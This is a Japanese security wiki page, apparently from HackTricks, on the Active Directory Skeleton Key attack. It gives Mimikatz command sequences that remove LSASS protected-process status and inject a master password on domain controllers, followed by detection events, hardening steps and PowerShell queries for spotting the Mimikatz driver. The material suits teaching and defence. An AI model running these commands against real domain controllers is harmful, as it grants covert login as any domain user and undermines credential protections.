# <span class="translation-source-anchor" id="skeleton-key"></span>スケルトンキー

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="skeleton-key-attack"></span>Skeleton Key攻撃

**Skeleton Key攻撃**は、各ドメインコントローラーのLSASSプロセスに**マスターパスワードを注入**することで、攻撃者が**Active Directoryの認証を回避**できる手法です。注入後は、マスターパスワード（デフォルトでは **`mimikatz`**）を使用して**任意のドメインユーザー**として認証できます。ユーザーの実際のパスワードも引き続き有効です。<sup>[[1]](#references)[[2]](#references)</sup>

主なポイント:

- すべてのDCで**Domain Admin/SYSTEM + SeDebugPrivilege**が必要で、**再起動のたびに再適用**する必要があります。<sup>[[2]](#references)</sup>
- 従来のMimikatz実装は、検証処理の**NTLM**と**Kerberos RC4 (etype 0x17)** をパッチします。AESのみの認証では、**RC4フック経由でこのスケルトンパスワードを受け付けません**。<sup>[[2]](#references)</sup>
- サードパーティ製LSA認証パッケージや、追加のスマートカード／MFAプロバイダーと競合する場合があります。<sup>[[2]](#references)</sup>
- Mimikatzモジュールでは、互換性の問題がある場合にKerberos/AESフックへの変更を避けるため、オプションのスイッチ`/letaes`を指定できます。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="execution"></span>実行

従来型のPPLで保護されていないLSASS:

```text
mimikatz # privilege::debug
mimikatz # misc::skeleton
```

**LSASSが保護プロセスライト（PPL）として実行されている**場合、ユーザーモードからのデバッグアクセスはブロックされます。以下の歴史的なMimikatzの手順では、カーネルドライバーを読み込み、LSASSにパッチを適用する前に保護を解除します。Credential Guardは別個の分離制御であり、PPLの同義語として使用すべきではありません。<sup>[[3]](#references)[[4]](#references)</sup>

```text
mimikatz # privilege::debug
mimikatz # !+
mimikatz # !processprotect /process:lsass.exe /remove   # drop PPL
mimikatz # misc::skeleton                               # inject master password 'mimikatz'
```

注入後は任意のドメインアカウントで認証しますが、パスワードには`mimikatz`（またはオペレーターが設定した値）を使用します。複数のDCがある環境では、**すべてのDC**で繰り返すことを忘れないでください。

## <span class="translation-source-anchor" id="mitigations"></span>緩和策

- **ログの監視**
  - System **イベントID 7045**（サービス／ドライバーのインストール）で、`mimidrv.sys`などの未署名ドライバーを検出します。
  - **Sysmon**：`mimidrv.sys`の読み込みをイベントID 7（ドライバーの読み込み）で検出します。非システムプロセスから`lsass.exe`への不審なアクセスはイベントID 10で検出します。
  - Security **イベントID 4673/4611**で、機密性の高い特権の使用やLSA認証パッケージ登録の異常を確認します。DCからのRC4 (etype 0x17)を使用した予期しない4624ログオンと相関させてください。
- **LSASSの強化**
  - サポートされている環境では、**RunAsPPL**と**Credential Guard**を有効にしておきます。これらは異なる保護を提供し、併用することでLSASSの秘密情報を変更または抽出しようとする試みのコストと、その試みを示すテレメトリが増加します。<sup>[[4]](#references)</sup>
  - 可能であれば旧式の**RC4**を無効にします。KerberosチケットをAESのみに制限すると、Skeleton Keyが使用するRC4フック経路を防げます。<sup>[[2]](#references)</sup>
- PowerShellですぐに実行できる調査:
  - 署名されていないカーネルドライバーのインストールを検出: `Get-WinEvent -FilterHashtable @{Logname='System';ID=7045} | ?{$_.message -like "*Kernel Mode Driver*"}`
  - Mimikatz ドライバーを調査: `Get-WinEvent -FilterHashtable @{Logname='System';ID=7045} | ?{$_.message -like "*Kernel Mode Driver*" -and $_.message -like "*mimidrv*"}`
  - 再起動後に PPL が適用されていることを確認: `Get-WinEvent -FilterHashtable @{Logname='System';ID=12} | ?{$_.message -like "*protected process*"}`

資格情報の保護を強化する方法については、[Windows の資格情報保護](../stealing-credentials/credentials-protections.md)をご覧ください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Netwrix – Active Directory における Skeleton Key 攻撃 (2022)](https://blog.netwrix.com/2022/11/29/skeleton-key-attack-active-directory/)
- [2] [TheHacker.recipes – スケルトンキー (2026)](https://www.thehacker.recipes/ad/persistence/skeleton-key/)
- [3] [TheHacker.Tools – Mimikatz misc::skeleton モジュール](https://tools.thehacker.recipes/mimikatz/modules/misc/skeleton)
- [4] [Microsoft Learn — LSA 保護の追加を構成する](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)

{{#include ../../banners/hacktricks-training.md}}
